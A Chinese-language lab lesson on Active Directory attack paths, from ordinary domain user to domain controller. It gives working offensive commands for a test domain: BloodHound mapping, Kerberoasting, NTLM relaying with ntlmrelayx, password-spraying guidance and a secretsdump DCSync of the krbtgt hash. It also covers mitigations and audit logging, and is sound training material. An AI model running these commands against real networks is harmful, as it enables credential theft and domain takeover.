域内攻击思路
========================================

本节导学
----------------------------------------

学完本节，你能把域内攻击拆成"控域控、控主机、控票据"三个目标，并为每个目标列出可用的四类手段（漏洞、凭证、配置、中继），最终画出一条从普通域用户到域控的最短路径。前置知识是 ``windows/domain/domain`` 的域与信任、``windows/domain/proto`` 的名称解析、``windows/domain/winkerberos`` 的票据。真实工作中，域内攻击的胜负不在工具，而在"路径是否成立"这个判断上。

原理
----------------------------------------

域把身份集中，于是攻击面也被集中到三类东西上：谁有权限（**身份与组**）、什么配置允许跨边界（**委派、信任、ACL、组策略**）、哪些协议会自动交出凭证（**名称解析、认证降级、中继**）。

生活化类比：一栋写字楼里，想进机房有三条路——复制某人的工牌（凭证）、走没锁的消防通道（配置错误）、骗前台帮你开门（协议投毒）。三条路对应三类完全不同的技术，但终点是同一间机房。

因果链：只要存在"低权限主体能影响高权限主体的执行或认证"的关系，就存在一条边。域内攻击的本质就是在图上找这条边，而不是逐个漏洞去试。

分类与判断
----------------------------------------

按目标分：

- 控域控：拿到域控的管理权限或目录数据库，等价于拿到全域。
- 控入域机器：拿下成员机，获取其上的凭证与配置，扩大可用身份集合。
- 获取服务票据：拿到高价值服务（如 Exchange、数据库）的票据，横向到业务系统。

按手段分：

- 漏洞类：域控或成员机上的未修补漏洞、以及 ADCS 等组件的配置缺陷。判据是补丁级别与组件版本。
- 凭证类：抓哈希、抓票据、口令喷洒、Kerberoasting，优先目标是域管理员、运维人员等高权限账号的哈希。判据是"能否拿到可用凭证"以及凭证的有效范围。
- 配置类：ACL 过度委派、约束委派、组策略可写、SYSVOL 可写。判据是"谁能写、写到哪一层"。
- 中继类：LLMNR/NBNS 投毒、NTLM 中继、SMB 签名缺失。判据是"目标是否强制签名、是否允许 NTLM"。

前置知识速查
----------------------------------------

- 目录查询：``Get-ADUser -Filter * -Properties MemberOf | Select-Object Name,MemberOf``。
- 组递归：``Get-ADGroupMember "Domain Admins" -Recursive``。
- 共享与签名：``Get-SmbServerConfiguration | Select-Object RequireSecuritySignature,EnableSMB1Protocol``。
- 会话枚举：``net session``、``qwinsta /server:TARGET``。
- 图分析：``SharpHound.exe -c All`` 采集后用 BloodHound 打开。

环境准备
----------------------------------------

- 靶场：自建实验域 ``DOMAIN.LOCAL``，域控 ``DC_IP``，两台成员机（一台跑 IIS、一台普通办公机）；或直接用 GOAD 的多域环境。
- 账户：普通域用户 ``DOMAIN\USER`` / ``PASS``，另有一个被委派了 OU 管理权的运维账户用于复现配置类路径。
- 工具：BloodHound 与 SharpHound、Impacket、Responder（分析模式 ``-A``）、Certipy。
- 观测：域控开启 4768、4769、4624、5136 审计，所有路径都要能用日志解释。

分步实操
----------------------------------------

第一步：先画图，再动手
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    SharpHound.exe -c All --ZipFileName hunt.zip
    Get-ADUser -Filter * -Properties MemberOf,AdminCount | Where-Object { $_.AdminCount -eq 1 } | Select-Object -First 10 Name

应看到：采集结果包含用户、计算机、组、GPO、OU、会话与 ACL 边；``AdminCount`` 为 1 的账户是曾被赋予高权限的"受保护"账户集合。

判读：``AdminCount`` 为 1 但当前不在任何管理组里的账户，往往是历史遗留的高权限账户，这类对象最容易成为突破口。

第二步：凭证获取的三条常见路径
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    Responder.exe -I INTERFACE -A
    impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request
    net accounts /domain

应看到：``Responder -A`` 只分析不应答，能看到网段内实际的名称解析流量；``GetUserSPNs`` 返回可爆破的服务票；``net accounts`` 给出域口令策略与锁定阈值。

判读：口令策略决定"能不能喷洒"，票据决定"能不能离线爆破"，投毒决定"能不能骗到认证"。三条路径互补，选哪条取决于目标的策略强度。

第三步：配置类路径判读
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    Get-ADOrganizationalUnit -Filter * | ForEach-Object { (Get-Acl "AD:$($_.DistinguishedName)").Access } | Select-Object IdentityReference,ActiveDirectoryRights
    Get-ADComputer -Filter { TrustedForDelegation -eq $true } -Properties TrustedForDelegation
    Get-GPO -All | Where-Object { $_.ModificationTime -gt (Get-Date).AddDays(-30) }

应看到：某普通组对某 OU 拥有 ``GenericAll`` 或 ``WriteProperty``；可委派机器列表；近期被修改的 GPO。

判读：能改 OU 内对象属性，就能给账户加 SPN、改口令、或改组策略链接。配置类路径的特点是"一次改动、长期有效"，也最容易被防守方通过变更审计发现。

第四步：中继与投毒
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    Get-SmbServerConfiguration | Select-Object RequireSecuritySignature
    nmap --script smb-security-mode -p 445 DC_IP
    impacket-ntlmrelayx -tf targets.txt -smb2support

应看到：成员机 ``RequireSecuritySignature`` 为 ``False`` 说明 SMB 签名未强制，中继可行；域控通常为 ``True``。

判读：中继的前提是"能骗到一次 NTLM 认证"加"目标不强制签名"。判据是这两条同时成立；关闭签名强制或禁用 NTLM 任一措施即可切断。

第五步：服务票据与业务系统
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    setspn -T DOMAIN.LOCAL -Q */*
    impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request -outputfile tgs.txt
    impacket-smbclient DOMAIN/USER:PASS@MEMBER_IP

应看到：高价值服务（邮件、数据库、文件服务）的 SPN 与对应账户；拿到服务票后可离线处理其密钥。

判读：邮件与协作系统往往是"身份密度最高"的服务，拿下它等于拿到大量真实账号的使用习惯与内容，这也是历史上这类系统被优先攻击的原因。

第六步：向域控收敛
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    impacket-secretsdump DOMAIN/USER:PASS@DC_IP -just-dc-user krbtgt
    Get-ADUser -Filter { AdminCount -eq 1 } -Properties MemberOf | Select-Object Name,MemberOf

应看到：具备复制权限的账户才能导出目录数据；不具备时返回拒绝访问。

判读：到域控的最后一跳通常是"拿到具备复制权限或域管身份的主体"。判据不是"有没有工具"，而是"当前身份是否已在高权限组或具备 DCSync 权限的 ACL 上"。

验证与判读
----------------------------------------

- 成功判据：能从普通域用户出发，给出一条每一步都有实测证据的路径，并标注每步留下的日志。
- 失败先查三件事：路径上的权限是否真的存在（ACL 而非猜测）；协议前提是否成立（签名、NTLM、时间）；目标补丁级别是否已修复对应缺陷。
- 优先级判据：配置类优先于凭证类，凭证类优先于漏洞类；能用合法权限完成的操作，风险与噪声都最低。
- 收敛验证：把路径画回图上，若某条边只有工具报告而无命令输出支撑，该边应视为未验证。

常见坑
----------------------------------------

- 只看工具报告不验证：现象是路径"存在"却走不通，原因是 ACL 继承与拒绝项被忽略。
- 忽略 SMB 签名：现象是中继一直失败，原因是目标强制签名。
- 喷洒触发锁定：现象是账户被锁，原因是没有先读口令策略。
- 把 AdminCount 当权限：现象是账户看似管理员实际无权限，原因是该属性是历史标记。
- 忽略日志代价：现象是路径走通但立刻被溯源，原因是每步都在域控留下高价值事件。

练习
----------------------------------------

1. 用 BloodHound 采集一次实验域，指出从普通用户到 Domain Admins 的最短路径有几跳。
2. 用 ACL 查询找出一个"普通用户可写属性"的 OU，说明它能被用来做什么。
3. 判断实验网段是否可做 NTLM 中继，给出两条判据与对应命令。
4. 枚举带 SPN 的账户，按"口令是否自动轮换"分类并说明攻击价值差异。
5. 综合题：在一个禁用了 NTLM、强制 SMB 签名、且启用了 LAPS 的环境里，重新评估前面三条路径的可行性，并给出剩下的最短路径。

小结
----------------------------------------

原理是"低权限主体能影响高权限主体的执行或认证就存在一条边"，判据是"边上的权限与协议前提是否同时成立"，动作是先画图、再验证边、最后按"配置优于凭证、凭证优于漏洞"排序执行。

参考链接
----------------------------------------

- `MITRE ATT&CK TA0006 Credential Access <https://attack.mitre.org/tactics/TA0006/>`_
- `MITRE ATT&CK TA0008 Lateral Movement <https://attack.mitre.org/tactics/TA0008/>`_
- `BloodHound <https://github.com/SpecterOps/BloodHound>`_
- `adsecurity.org <https://adsecurity.org/>`_
